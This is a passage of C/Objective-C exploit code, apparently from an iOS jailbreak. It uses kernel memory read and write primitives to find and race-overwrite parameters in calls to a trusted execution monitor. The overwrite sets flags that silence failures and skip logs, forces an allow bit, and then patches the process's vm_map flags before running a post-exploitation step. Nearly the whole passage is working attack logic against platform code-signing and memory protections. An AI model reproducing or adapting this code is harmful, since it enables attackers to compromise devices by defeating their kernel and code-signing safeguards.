          uint8_t* buf = (uint8_t*)calloc(1, 0x4000);
          P1zKey keys[200]; int nk = 0; memset(keys, 0, sizeof(keys));
          struct timespec s0, sn; clock_gettime(CLOCK_MONOTONIC, &s0);
          int hwin = 0;
          while (1) {
              clock_gettime(CLOCK_MONOTONIC, &sn);
              double el = (double)(sn.tv_sec - s0.tv_sec) + (double)(sn.tv_nsec - s0.tv_nsec) / 1e9;
              if (el >= 5.0) break;
              if (krw_kreadbuf(ksBase, buf, 0x4000) != KRWStatusOK) continue;
              uint64_t* q = (uint64_t*)buf;
              for (uint32_t o = 0x100; o <= 0x3e00; o += 8) {
                  uint64_t cp = q[(o + 8) >> 3];
                  if (cp != ksBase + o + 0xd8ULL) continue;
                  uint64_t pp = q[o >> 3];
                  if (pp < ksBase + 0x100 || pp >= ksBase + 0x3f00 || (pp & 7)) continue;
                  uint32_t pOff = (uint32_t)(pp - ksBase);
                  uint32_t csOff = (uint32_t)(cp - ksBase);
                  if (pOff + 0x20 > 0x4000 || csOff + 16 > 0x4000) continue;
                  uint32_t sel = P1mRd32(buf + pOff);
                  uint32_t na = P1mRd32(buf + pOff + 0xc);
                  uint32_t nout = P1mRd32(buf + pOff + 0x10);
                  if (sel < 1 || sel > 56 || sel == 2 || sel == 41 || na < 1 || na > 5 || nout != 0) continue;
                  if (q[csOff >> 3] != txmAS) continue;
                  P1zAddKey(keys, &nk, o, pOff, csOff, sel, na, nout, q[pOff >> 3]);
              }
          }
          P1zSortKeys(keys, nk);
          TXMP1_LOG(@"HIST1Z keys=%d ops=%llu ok=%llu err=%u", nk, (unsigned long long)gP1mOps[3], (unsigned long long)gP1mOK[3], gP1mErr[3]);
          for (int i = 0; i < nk && i < 12; i++) {
              TXMP1_LOG(@"ZKEY %d pOff=%#x o=%#x csOff=%#x cnt=%u sel=%u na=%u origQ0=%#llx", i, keys[i].pOff, keys[i].o, keys[i].csOff, keys[i].cnt, keys[i].sel, keys[i].na, (unsigned long long)keys[i].origQ0);
          }
          // Take top keys with distinct pOff (caller-owned P = ksBase + pOff)
          for (int i = 0; i < nk && nTgt < 6; i++) {
              uint32_t na = keys[i].na;
              tgtP[nTgt] = ksBase + keys[i].pOff;
              tgtOrigQ0[nTgt] = keys[i].origQ0;
              tgtQHi[nTgt] = ((uint64_t)na << 32) | 0x00010100ULL; // failure_fatal=0, failure_silent=1, skip_logs=1
              nTgt++;
          }
          free(buf);
      }

      BOOL hit = NO;
      uint64_t checks = 0, writes = 0;
      struct timespec r0, rn, rl, la; clock_gettime(CLOCK_MONOTONIC, &r0); rl = r0; la = r0;
      if (nTgt > 0) {
          while (!hit) {
              for (int k = 0; k < nTgt; k++) {
                  uint64_t v = 0;
                  if (krw_kreadbuf(tgtP[k], &v, 8) != KRWStatusOK) continue;
                  checks++;
                  if (v == tgtOrigQ0[k]) {
                      krw_kwrite64_exact_noreadback(tgtP[k] + 8, tgtQHi[k]);
                      krw_kwrite64_exact_noreadback(tgtP[k], 0x29ULL);
                      writes++;
                  }
              }
              // Check allowByte roughly every 5ms
              clock_gettime(CLOCK_MONOTONIC, &rn);
              double dl = (double)(rn.tv_sec - la.tv_sec) + (double)(rn.tv_nsec - la.tv_nsec) / 1e9;
              if (dl >= 0.005) {
                  la = rn;
                  if (TXMP1Read(txmAS + 0x30, &allowAfter, 1) && (allowAfter & 1)) { hit = YES; break; }
              }
              double sinceLog = (double)(rn.tv_sec - rl.tv_sec) + (double)(rn.tv_nsec - rl.tv_nsec) / 1e9;
              if (sinceLog >= 2.0) {
                  rl = rn;
                  uint64_t fret = 0; TXMP1Read(tgtP[0] + 0x14, &fret, 8);
                  double el = (double)(rn.tv_sec - r0.tv_sec) + (double)(rn.tv_nsec - r0.tv_nsec) / 1e9;
                  TXMP1_LOG(@"RACE1Z t=%.1f checks=%llu writes=%llu ops=%llu ok=%llu err=%u lastRet0=%#llx allow=%u",
                            el, (unsigned long long)checks, (unsigned long long)writes,
                            (unsigned long long)gP1mOps[3], (unsigned long long)gP1mOK[3], gP1mErr[3],
                            (unsigned long long)fret, allowAfter);
              }
              double elTot = (double)(rn.tv_sec - r0.tv_sec) + (double)(rn.tv_nsec - r0.tv_nsec) / 1e9;
              if (elTot >= 55.0) break;
          }
      }

      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      gEStop = 1; __sync_synchronize();
      pthread_join(wth, NULL);
      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      uint32_t csflagsEnd = 0; TXMP1Read(procRO + 0x24, &csflagsEnd, 4);
      TXMP1_LOG(@"FINAL allowByte=%u csflags=%#x checks=%llu writes=%llu ops=%llu", allowAfter, csflagsEnd, (unsigned long long)checks, (unsigned long long)writes, (unsigned long long)gP1mOps[3]);

      if (allowAfter & 1) {
          uint64_t f8q = TXMP1Read64(map + 0xf8);
          uint64_t newF8 = (f8q | 0x800ULL) & ~0x4ULL;
          TXMP1_LOG(@"vm_map+0xf8 before=%#llx target=%#llx", (unsigned long long)f8q, (unsigned long long)newF8);
          if (f8q != newF8) krw_kwrite64_exact_noreadback(map + 0xf8, newF8);
      }

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d allowByte=%u PASS", ds, allowAfter);
      if ((allowAfter & 1) && ds == KRWStatusOK) {
          P1rPostExecAll(map);
      }
      finish(ds == KRWStatusOK);
    });
}
